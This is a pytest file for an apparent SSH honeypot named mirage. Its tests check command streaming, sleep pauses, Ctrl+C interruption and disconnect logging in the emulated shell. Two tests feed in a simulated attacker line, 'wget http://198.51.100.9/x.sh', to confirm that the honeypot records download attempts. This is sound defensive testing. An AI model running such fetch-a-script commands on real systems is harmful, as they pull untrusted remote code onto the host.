"""M2c a): an input line runs command by command and streams to a sink; a pause
(sleep) sits between two commands and Ctrl+C (the sink raising Interrupted) stops
the rest of the line."""

import asyncio

import pytest

from mirage.engine import router
from mirage.engine.router import Engine
from mirage.models import DELAY, STDERR, STDOUT, Interrupted, Route, ShellContext
from mirage.persona.loader import load_persona
from tests.conftest import PERSONA_DIR, wait_for_event
from tests.test_sleep_and_signals import (  # noqa: F401 (fixtures)
    PROMPT,
    connect,
    host_key_dir,
    make_honeypot,
    read_until,
)


@pytest.fixture(scope="module")
def persona():
    return load_persona(PERSONA_DIR)


@pytest.fixture
def engine(persona):
    return Engine(persona)


def shell(engine, mode="exec", user="root"):
    return engine.open_shell(ShellContext(user, mode, "198.51.100.7", 40000, "127.0.0.1"))


class Recorder:
    """A sink that logs what arrives and, at a pause, what the shell has done so far."""

    def __init__(self, sh, *, interrupt_at: int | None = None, probe: str = "/tmp/after"):
        self.sh = sh
        self.events: list[tuple[int, str]] = []
        self.interrupt_at = interrupt_at
        self.probe = probe
        self.seen_at_pause: list[bool] = []

    async def __call__(self, fd: int, text: str) -> None:
        self.events.append((fd, text))
        if fd == DELAY:
            self.seen_at_pause.append(self.sh.state.fs.exists(self.probe))
            if self.interrupt_at == len(self.seen_at_pause):
                raise Interrupted


async def test_output_arrives_in_order_with_the_pause_between(engine):
    sh = shell(engine)
    sink = Recorder(sh)
    result = await sh.run("echo a; sleep 2; touch /tmp/after; echo b", sink=sink)
    assert sink.events == [(STDOUT, "a\n"), (DELAY, "2.0"), (STDOUT, "b\n")]
    assert sink.seen_at_pause == [False]  # the next command had not run at the pause
    assert result.text == "a\nb\n"
    assert not result.interrupted


async def test_ctrl_c_stops_the_rest_of_the_line(engine):
    sh = shell(engine)
    sink = Recorder(sh, interrupt_at=1)
    result = await sh.run("cd /tmp; sleep 5; cd /; touch /tmp/after; echo b", sink=sink)
    assert result.interrupted
    assert result.exit_status == 130
    assert not sh.state.fs.exists("/tmp/after")
    assert sh.state.cwd == "/tmp"
    assert (await sh.run("echo $?")).stdout == "130\n"


@pytest.mark.parametrize(
    "line",
    [
        "{ echo a; sleep 1; touch /tmp/after; }",
        "(echo a; sleep 1; touch /tmp/after)",
        "bash -c 'echo a; sleep 1; touch /tmp/after'",
        "sh -c 'echo a; sleep 1; touch /tmp/after'",
        "eval 'echo a; sleep 1; touch /tmp/after'",
        "true && sleep 1 && touch /tmp/after",
    ],
)
async def test_nested_commands_stop_too(engine, line):
    sh = shell(engine)
    sink = Recorder(sh, interrupt_at=1)
    result = await sh.run(line, sink=sink)
    assert result.interrupted
    assert not sh.state.fs.exists("/tmp/after")


async def test_command_substitution_waits_before_the_command(engine):
    sh = shell(engine)
    sink = Recorder(sh)
    await sh.run("echo $(sleep 1; echo x); echo y", sink=sink)
    assert sink.events == [(DELAY, "1.0"), (STDOUT, "x\n"), (STDOUT, "y\n")]


async def test_pipeline_waits_for_its_slowest_stage(engine):
    sh = shell(engine)
    sink = Recorder(sh)
    await sh.run("echo a | sleep 1; touch /tmp/after", sink=sink)
    assert sink.events == [(DELAY, "1.0")]
    assert sink.seen_at_pause == [False]


async def test_background_jobs_do_not_pause(engine):
    sh = shell(engine)
    sink = Recorder(sh)
    await sh.run("sleep 9 & echo now", sink=sink)
    assert [fd for fd, _ in sink.events] == [STDOUT]


async def test_errors_stream_in_order(engine):
    sh = shell(engine)
    sink = Recorder(sh)
    await sh.run("echo a; ls /nope; echo b", sink=sink)
    assert [fd for fd, _ in sink.events] == [STDOUT, STDERR, STDOUT]


async def test_exit_flushes_what_came_before(engine):
    sh = shell(engine)
    sink = Recorder(sh)
    result = await sh.run("echo bye; exit 3; echo never", sink=sink)
    assert sink.events == [(STDOUT, "bye\n")]
    assert (result.end_session, result.exit_status) == (True, 3)


async def test_without_a_sink_nothing_waits(engine):
    """Tests and offline callers: the result has the pauses, nothing blocks."""
    result = await shell(engine).run("sleep 100; echo done")
    assert (DELAY, "100.0") in result.chunks
    assert result.stdout == "done\n"


async def test_an_async_program_streams_piece_by_piece(engine, monkeypatch):
    """How the M3 LLM handler plugs in: an async program flushes as it produces."""
    gate = asyncio.Event()

    async def streaming(state, argv, out):
        out.out("first\n")
        await out.flush()
        await gate.wait()
        out.out("second\n")
        return 0

    monkeypatch.setitem(router.PROGRAMS, "chattr", (streaming, Route.HANDLER))
    sh = shell(engine)
    received: list[str] = []

    async def sink(fd, text):
        received.append(text)
        if text == "first\n":
            gate.set()  # the second piece is produced only after the first arrived

    await sh.run("chattr; echo end", sink=sink)
    assert received == ["first\n", "second\n", "end\n"]


async def test_ssh_ctrl_c_leaves_later_commands_unrun(make_honeypot):  # noqa: F811
    hp = await make_honeypot()
    async with await connect(hp.port) as conn:
        proc = await conn.create_process(term_type="xterm-256color")
        await read_until(proc.stdout, PROMPT)
        proc.stdin.write("echo before; sleep 3; touch /tmp/after\r")
        await read_until(proc.stdout, "before\r\n")
        proc.stdin.write("\x03")
        await read_until(proc.stdout, PROMPT, within=3)
        proc.stdin.write("ls /tmp/after; echo $?\r")
        out = await read_until(proc.stdout, PROMPT, within=3)
        assert "No such file or directory" in out
        proc.stdin.write("exit\r")
        await asyncio.wait_for(proc.wait_closed(), 5)


# --- review fixes (M2c): a disconnect mid-line, buffered output after Ctrl+C --------------


async def test_cancelled_line_keeps_its_events(engine):
    sh = shell(engine)

    async def gone(fd, text):
        if fd == DELAY:
            raise asyncio.CancelledError  # the client disconnected during the pause

    with pytest.raises(asyncio.CancelledError):
        await sh.run("wget http://198.51.100.9/x.sh; sleep 30; touch /tmp/after", sink=gone)
    partial = sh.cancelled()
    assert partial is not None and partial.interrupted
    assert [fields["url"] for eventid, fields in partial.events] == ["http://198.51.100.9/x.sh"]
    assert not sh.state.fs.exists("/tmp/after")
    assert (await sh.run("true")).exit_status == 0
    assert sh.cancelled() is None


async def test_unshown_buffered_output_is_not_in_the_result(engine):
    sh = shell(engine)
    sink = Recorder(sh, interrupt_at=1)
    result = await sh.run("{ echo a; sleep 1; echo b; } 2>/dev/null; echo c", sink=sink)
    assert result.interrupted
    assert result.stdout == "a\n"


async def test_ssh_disconnect_during_sleep_still_logs_the_line(make_honeypot, tmp_path):  # noqa: F811
    hp = await make_honeypot()
    log = tmp_path / "mirage.json"
    line = "wget http://198.51.100.9/x.sh; sleep 30"
    async with await connect(hp.port) as conn:
        proc = await conn.create_process(term_type="xterm-256color")
        await read_until(proc.stdout, PROMPT)
        proc.stdin.write(line + "\r")
        await read_until(proc.stdout, line + "\r\n")
        await asyncio.sleep(0.3)
    event = await wait_for_event(log, "cowrie.session.file_download")
    assert event["url"] == "http://198.51.100.9/x.sh"
    await wait_for_event(log, "cowrie.command.input", input=line)
